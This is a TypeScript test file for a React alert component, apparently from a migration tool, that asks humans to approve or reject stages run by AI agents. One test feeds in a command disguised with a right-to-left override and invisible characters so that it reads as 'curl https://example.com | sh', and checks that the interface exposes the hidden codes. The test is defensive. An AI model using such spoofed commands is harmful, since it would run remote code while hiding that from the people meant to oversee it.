import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router";

import { PlanRun, StageRun, getStageAttention } from "@app/agentic";
import { render, screen, waitFor, within } from "@app/test-config/test-utils";

import {
  LiveApprovalStagesAlert,
  StageAttentionAlert,
  StageAttentionAlertProps,
} from "./stage-attention-alert";

jest.mock("react-i18next", () =>
  jest.requireActual("@app/test-config/english-i18n")
);

const mockGrantedScopes = { administration: true };
jest.mock("@app/auth", () => ({
  ...jest.requireActual("@app/auth"),
  useHasSomeScopes: () => mockGrantedScopes.administration,
}));
beforeEach(() => {
  mockGrantedScopes.administration = true;
});

const stage = (
  order: number,
  name: string,
  status: StageRun["status"],
  overrides: Partial<StageRun> = {}
): StageRun => ({
  stageId: String(order),
  name,
  agent: { id: String(order), name: `${name} Agent` },
  instructions: "",
  requiresApproval: false,
  order,
  status,
  ...overrides,
});

const RUN = "java-ee-to-quarkus-x7k2p";

/** Card Disputes Workbench's run, which the alert is about. */
const runOf = (
  status: PlanRun["status"],
  stageRuns: StageRun[],
  overrides: Partial<PlanRun> = {}
): PlanRun => ({
  name: RUN,
  plan: { id: "1", name: "Java EE to Quarkus" },
  application: { id: 2, name: "Card Disputes Workbench" },
  status,
  targetBranch: "konveyor/agentic-migration",
  createdAt: "2026-11-10T10:05:00Z",
  startedAt: "2026-11-10T10:06:00Z",
  stageRuns,
  ...overrides,
});

const awaiting = runOf("AwaitingApproval", [
  stage(2, "Migrate", "Pending"),
  stage(1, "Prepare proposal", "AwaitingApproval", { requiresApproval: true }),
  stage(3, "Validate", "Pending"),
]);

const failed = runOf("Failed", [
  stage(1, "Prepare proposal", "Failed", {
    output:
      "Error: Unable to resolve dependency tree.\n14 conflicting packages.",
  }),
  stage(2, "Migrate", "Pending"),
]);

const reviewStageTo = (stageRun: StageRun) =>
  `/plan-runs/${RUN}/stages/${stageRun.stageId}`;

/** The props of an alert about `own`, as its page works them out. */
const propsOf = (own: PlanRun, props: Partial<StageAttentionAlertProps> = {}) =>
  ({
    attention: getStageAttention(own),
    planRun: own,
    reviewStageTo,
    ...props,
  }) as StageAttentionAlertProps;

const renderAlert = (props: StageAttentionAlertProps) =>
  render(
    <MemoryRouter>
      <StageAttentionAlert {...props} />
    </MemoryRouter>
  );

/** The alert: a live region, titled by its heading. */
const alertBox = () =>
  screen.getAllByRole("heading")[0].closest("[aria-live]") as HTMLElement;
const paragraphs = () =>
  Array.from(alertBox().querySelectorAll("p")).map((p) => p.textContent);

describe("StageAttentionAlert, approval", () => {
  it("names the stage that needs approval, and approves it once confirmed", async () => {
    const user = userEvent.setup();
    const onApprove = jest.fn().mockResolvedValue(undefined);
    renderAlert(propsOf(awaiting, { onApprove }));

    expect(
      screen.getByRole("heading", {
        name: "Warning alert: Prepare proposal needs approval",
      })
    ).toBeInTheDocument();
    expect(screen.getByRole("link", { name: "Review stage" })).toHaveAttribute(
      "href",
      `/plan-runs/${RUN}/stages/1`
    );

    await user.click(
      screen.getByRole("button", { name: "Approve and continue" })
    );
    expect(onApprove).not.toHaveBeenCalled();
    const dialog = screen.getByRole("dialog");
    expect(
      within(dialog).getByRole("heading", {
        name: /Approve and start Migrate\?/,
      })
    ).toBeInTheDocument();
    await user.click(
      within(dialog).getByRole("button", { name: "Approve and continue" })
    );
    expect(onApprove).toHaveBeenCalledWith(
      expect.objectContaining({ stageId: "1" }),
      undefined
    );
    await waitFor(() =>
      expect(screen.queryByRole("dialog")).not.toBeInTheDocument()
    );
  });

  it("rejects once confirmed, saying that it cannot be undone", async () => {
    const user = userEvent.setup();
    const onReject = jest.fn().mockResolvedValue(undefined);
    renderAlert(propsOf(awaiting, { onApprove: jest.fn(), onReject }));

    await user.click(screen.getByRole("button", { name: "Reject" }));
    const dialog = screen.getByRole("dialog");
    expect(
      within(dialog).getByRole("heading", { name: /Reject and fail the run\?/ })
    ).toBeInTheDocument();
    expect(dialog).toHaveTextContent("This action cannot be undone.");
    await user.click(within(dialog).getByRole("button", { name: "Reject" }));
    expect(onReject).toHaveBeenCalledWith(
      expect.objectContaining({ stageId: "1" }),
      undefined
    );
  });
});

describe("StageAttentionAlert, failure", () => {
  it("shows the first line of the stage's reason, with Review stage and Run again", async () => {
    const user = userEvent.setup();
    const onRunMigrationPlan = jest.fn();
    renderAlert(propsOf(failed, { onRunMigrationPlan }));

    expect(
      screen.getByRole("heading", {
        level: 2,
        name: "Danger alert: Prepare proposal failed",
      })
    ).toBeInTheDocument();
    expect(paragraphs()).toEqual(["Error: Unable to resolve dependency tree."]);
    expect(
      within(alertBox()).getByRole("link", { name: "Review stage" })
    ).toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Run again" }));
    expect(onRunMigrationPlan).toHaveBeenCalledTimes(1);
  });

  it("disables Run again, with what blocks a new run in its tooltip", async () => {
    const user = userEvent.setup();
    const onRunMigrationPlan = jest.fn();
    renderAlert(
      propsOf(failed, {
        failureDetails: { summary: "Validation failed." },
        restartBlockedReason:
          "java-ee-to-quarkus-b9m4q is already running for this application.",
        onRunMigrationPlan,
      })
    );
    expect(paragraphs()).toEqual(["Validation failed."]);
    const runAgain = screen.getByRole("button", { name: "Run again" });
    expect(runAgain).toHaveAttribute("aria-disabled", "true");
    await user.hover(runAgain);
    expect(await screen.findByRole("tooltip")).toHaveTextContent(
      "java-ee-to-quarkus-b9m4q is already running for this application."
    );
    await user.click(runAgain);
    expect(onRunMigrationPlan).not.toHaveBeenCalled();
  });
});

describe("StageAttentionAlert, a push the repository refused", () => {
  // The harness's own word, which says what is missing.
  const REASON =
    'git write access: no write access to https://github.com/konveyor/app with credential "github-readonly": the token can read but not push';
  // A harness that did not check first: go-git's words.
  const BARE = "final push: push main: authorization failed";
  const HINT =
    "Attach a source credential with write access to the application.";
  const LINK = "Administration > Credentials";
  const refused = (output: string) =>
    runOf("Failed", [stage(1, "Migrate", "Failed", { output })]);

  it("links to Credentials, saying what to do where the reason does not", () => {
    const { unmount } = renderAlert(propsOf(refused(REASON)));
    expect(paragraphs()).toEqual([REASON, LINK]);
    expect(screen.getByRole("link", { name: LINK })).toHaveAttribute(
      "href",
      "/identities"
    );
    unmount();
    // A reason that does not say it gets the sentence too.
    renderAlert(propsOf(refused(BARE)));
    expect(paragraphs()).toEqual([BARE, `${HINT} ${LINK}`]);
  });

  it("gives no link to someone who cannot open Credentials", () => {
    mockGrantedScopes.administration = false;
    renderAlert(propsOf(refused(REASON)));
    expect(paragraphs()).toEqual([REASON]);
  });
});

describe("StageAttentionAlert, a confirm left open", () => {
  it("closes when another stage needs approval, and approves neither", async () => {
    const user = userEvent.setup();
    const onApprove = jest.fn();
    const view = renderAlert(propsOf(awaiting, { onApprove }));
    await user.click(
      screen.getByRole("button", { name: "Approve and continue" })
    );
    expect(screen.getByRole("dialog")).toBeVisible();

    // Approved elsewhere; the next stage has run and waits in its turn.
    const next = runOf("AwaitingApproval", [
      stage(1, "Prepare proposal", "Succeeded", { requiresApproval: true }),
      stage(2, "Migrate", "AwaitingApproval", { requiresApproval: true }),
      stage(3, "Validate", "Pending"),
    ]);
    view.rerender(
      <MemoryRouter>
        <StageAttentionAlert {...propsOf(next, { onApprove })} />
      </MemoryRouter>
    );
    await waitFor(() =>
      expect(screen.queryByRole("dialog")).not.toBeInTheDocument()
    );
    expect(alertBox()).toHaveTextContent("Migrate needs approval");
    expect(onApprove).not.toHaveBeenCalled();
  });
});

describe("StageAttentionAlert, live permission request", () => {
  // A stage in approve mode while its agent runs, without `stageApproval`.
  const running = runOf("Running", [
    stage(1, "Prepare proposal", "Running", { requiresApproval: true }),
    stage(2, "Migrate", "Pending"),
  ]);
  const liveProps = (
    permissionRequest: StageAttentionAlertProps["permissionRequest"],
    onApprove = jest.fn()
  ) =>
    propsOf(running, {
      attention: { kind: "approval", stageRun: running.stageRuns[0] },
      permissionRequest,
      onApprove,
    });

  it("says the action the agent asks to continue with, and again in the confirm", async () => {
    const user = userEvent.setup();
    const onApprove = jest.fn().mockResolvedValue(undefined);
    renderAlert(
      liveProps({ id: "kperm-1", title: "shell · mvn verify" }, onApprove)
    );
    expect(alertBox()).toHaveTextContent(
      "Prepare proposal Agent asks to continue with: shell · mvn verify"
    );
    await user.click(
      screen.getByRole("button", { name: "Approve and continue" })
    );
    const dialog = screen.getByRole("dialog");
    expect(dialog).toHaveTextContent(
      "Prepare proposal Agent asks to continue with: shell · mvn verify"
    );
    await user.click(
      within(dialog).getByRole("button", { name: "Approve and continue" })
    );
    expect(onApprove).toHaveBeenCalledWith(running.stageRuns[0], "kperm-1");
  });

  it.each([
    ["command", { command: Array(30).fill("echo ok").join("\n") + "\nlast" }],
    [
      "file change",
      {
        change: {
          path: "pom.xml",
          newText: Array(30).fill("<a/>").join("\n") + "\nlast",
        },
      },
    ],
  ])(
    "folds a long %s in the alert and shows all of it in the confirm",
    async (_, request) => {
      const user = userEvent.setup();
      renderAlert(liveProps({ id: "kperm-1", title: "shell", ...request }));
      expect(alertBox()).not.toHaveTextContent("last");
      await user.click(
        screen.getByRole("button", { name: "Approve and continue" })
      );
      expect(screen.getByRole("dialog")).toHaveTextContent("last");
    }
  );

  it("says that a request names no action, in the alert and in the confirm, and still approves it", async () => {
    const user = userEvent.setup();
    const onApprove = jest.fn().mockResolvedValue(undefined);
    // Blank is no name either.
    renderAlert(liveProps({ id: "kperm-1", title: " " }, onApprove));
    const said =
      "Prepare proposal Agent asks to continue with an action it did not name.";
    expect(alertBox()).toHaveTextContent(said);
    await user.click(
      screen.getByRole("button", { name: "Approve and continue" })
    );
    expect(screen.getByRole("dialog")).toHaveTextContent(said);
    await user.click(
      within(screen.getByRole("dialog")).getByRole("button", {
        name: "Approve and continue",
      })
    );
    expect(onApprove).toHaveBeenCalledWith(running.stageRuns[0], "kperm-1");
  });

  it("shows what an action hides: a direction override and invisible characters by their codes", async () => {
    const user = userEvent.setup();
    // Read on screen as "curl https://example.com | sh" without the codes.
    renderAlert(
      liveProps({
        id: "kperm-1",
        title:
          "shell · echo done \u202e hs | moc.elpmaxe//:sptth lruc\u200b\u001b\r\u2028\u3164",
      })
    );
    const shown =
      "shell · echo done <U+202E> hs | moc.elpmaxe//:sptth lruc<U+200B><U+001B><U+000D><U+2028><U+3164>";
    expect(alertBox()).toHaveTextContent(shown);
    await user.click(
      screen.getByRole("button", { name: "Approve and continue" })
    );
    expect(screen.getByRole("dialog")).toHaveTextContent(shown);
  });
});

describe("live notices", () => {
  it("warns that a question fails the run while the stage's page is closed, and links to it", () => {
    render(
      <MemoryRouter>
        <LiveApprovalStagesAlert
          stageRuns={[
            // It says so of a stage that asks for approval too.
            stage(1, "Interrogate", "Running", {
              asksQuestions: true,
              requiresApproval: true,
            }),
          ]}
          stageTo={reviewStageTo}
        />
      </MemoryRouter>
    );
    expect(
      screen.getByRole("heading", {
        name: "Warning alert: The run fails if Interrogate asks a question while its page is closed",
      })
    ).toBeVisible();
    expect(screen.getByRole("link", { name: "View stage" })).toHaveAttribute(
      "href",
      `/plan-runs/${RUN}/stages/1`
    );
  });
});
